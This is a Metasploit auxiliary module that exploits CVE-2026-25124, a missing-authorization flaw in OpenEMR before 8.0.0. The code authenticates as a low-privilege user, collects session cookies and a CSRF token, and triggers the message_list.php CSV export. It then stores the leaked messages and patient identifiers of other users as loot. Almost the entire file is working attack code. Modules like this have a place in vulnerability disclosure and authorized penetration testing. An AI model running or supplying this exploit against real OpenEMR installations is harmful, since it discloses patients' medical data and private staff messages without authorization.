##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message List Report Export Missing Authorization',
        'Description' => %q{
          Authorization bypass / information disclosure (CWE-862) in OpenEMR
          prior to 8.0.0. interface/reports/message_list.php runs its
          message-list queries (all users' messages and patient identifiers)
          with no permission check; only a CSRF token gates it. A low-privilege
          authenticated user can export the full message list via
          form_csvexport=true, disclosing other users' messages and patient
          data.
        },
        'Author' => [
          'AMENDER / Rezwanul Haque', # synthesized PoC / module author
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25124']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default'])
      ]
    )
  end

  def base_uri
    normalize_uri(target_uri.path.empty? ? '/' : target_uri.path)
  end

  # Accumulate Set-Cookie values from a response into the running jar.
  def merge_cookies(jar, res)
    return jar unless res

    res.get_cookies.to_s.split(';').each do |pair|
      k, v = pair.strip.split('=', 2)
      next if k.nil? || k.empty? || v.nil?

      jar[k] = v
    end
    jar
  end

  def cookie_string(jar)
    jar.map { |k, v| "#{k}=#{v}" }.join('; ')
  end

  # Extract the csrf_token_form token handling both attribute orders.
  def extract_csrf(body)
    return nil if body.nil?

    if (m = body.match(/name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/))
      return m[1]
    end

    if (m = body.match(/value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/))
      return m[1]
    end

    nil
  end

  # Best-effort: prime a PHP session cookie by hitting the login screen.
  def seed_session(jar)
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(base_uri, 'interface', 'login', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    merge_cookies(jar, res)
  end

  def do_login(jar)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(base_uri, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie_string(jar),
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    return nil unless res

    merge_cookies(jar, res)

    location = res.headers['Location'].to_s
    body = res.body.to_s

    unless [200, 301, 302, 303].include?(res.code)
      return nil
    end

    if location =~ /login_screen\.php/ || location =~ /error=1/ ||
       body =~ /login_screen\.php/ || body =~ /error=1/
      return nil
    end

    # Pull token_main from the Location header or the returned body if present.
    token = nil
    if location =~ /token_main=([^&"'\s]+)/
      token = Regexp.last_match(1)
    elsif body =~ /token_main=([^&"'\s]+)/
      token = Regexp.last_match(1)
    end

    token.to_s
  end

  # Finalize the frameset session (best effort; tolerant of missing token).
  def finalize_session(jar, token)
    uri = normalize_uri(base_uri, 'interface', 'main', 'main.php')
    vars = { 'site' => datastore['SITE'] }
    vars['token_main'] = token unless token.to_s.empty?

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => uri,
      'cookie' => cookie_string(jar),
      'vars_get' => vars
    )
    merge_cookies(jar, res)
  end

  def get_csrf_token(jar)
    # Prefer the dynamic_finder token source (matches the working PoC).
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(base_uri, 'interface', 'main', 'finder', 'dynamic_finder.php'),
      'cookie' => cookie_string(jar),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    merge_cookies(jar, res)
    token = extract_csrf(res && res.body)
    return token if token

    # Fall back to the vulnerable endpoint's own GET form.
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(base_uri, 'interface', 'reports', 'message_list.php'),
      'cookie' => cookie_string(jar),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    merge_cookies(jar, res)
    extract_csrf(res && res.body)
  end

  def run
    fail_markers = ['login_screen.php', 'not authorized', 'Access denied', 'csrfNotVerified']
    confirm_marker = 'AMNDRLEAKx7'

    jar = {}

    print_status("Seeding PHP session on #{peer} ...")
    seed_session(jar)

    print_status("Authenticating as '#{datastore['USERNAME']}' (site=#{datastore['SITE']}) ...")
    token = do_login(jar)
    if token.nil?
      print_error('Login failed (redirected to login_screen.php / error=1 / no response).')
      return
    end

    print_status('Finalizing login session (main.php) ...')
    finalize_session(jar, token)

    print_status('Retrieving CSRF token (csrf_token_form) ...')
    csrf = get_csrf_token(jar)
    if csrf.nil? || csrf.empty?
      print_error('Could not obtain csrf_token_form; cannot reach CSRF-gated endpoint.')
      return
    end
    print_good("CSRF token obtained: #{csrf}")

    print_status('Sending message_list.php CSV export (form_csvexport=true) ...')
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(base_uri, 'interface', 'reports', 'message_list.php'),
      'cookie' => cookie_string(jar),
      'vars_get' => { 'site' => datastore['SITE'] },
      'vars_post' => {
        'csrf_token_form' => csrf,
        'form_refresh' => 'true',
        'form_csvexport' => 'true',
        'form_from_date' => '2000-01-01',
        'form_to_date' => '2100-12-31'
      }
    )

    unless res
      print_error('No response to the export request.')
      return
    end

    body = res.body.to_s

    if body.include?('Site ID is missing') || body =~ /session.?timeout/i
      print_error('Response indicates missing site / session timeout; exploit not applied.')
      return
    end

    fail_markers.each do |marker|
      if body.include?(marker)
        print_error("Response contains failure marker '#{marker}'; authorization not bypassed.")
        return
      end
    end

    unless body.include?(confirm_marker)
      print_error("Confirmation marker '#{confirm_marker}' not present; target not vulnerable or no disclosed data.")
      return
    end

    print_good('Vulnerable! Missing authorization confirmed (CVE-2026-25124).')
    print_good("Disclosed data contains marker '#{confirm_marker}' from another user's message.")

    excerpt = body.lines.grep(/#{Regexp.escape(confirm_marker)}/).first
    print_good("Evidence: #{excerpt.to_s.strip}") if excerpt

    path = store_loot(
      'openemr.message_list.csv',
      'text/csv',
      rhost,
      body,
      'message_list_export.csv',
      'OpenEMR message list CSV export (CVE-2026-25124 authz bypass)'
    )
    print_good("Exported message list saved to: #{path}")
  end
end
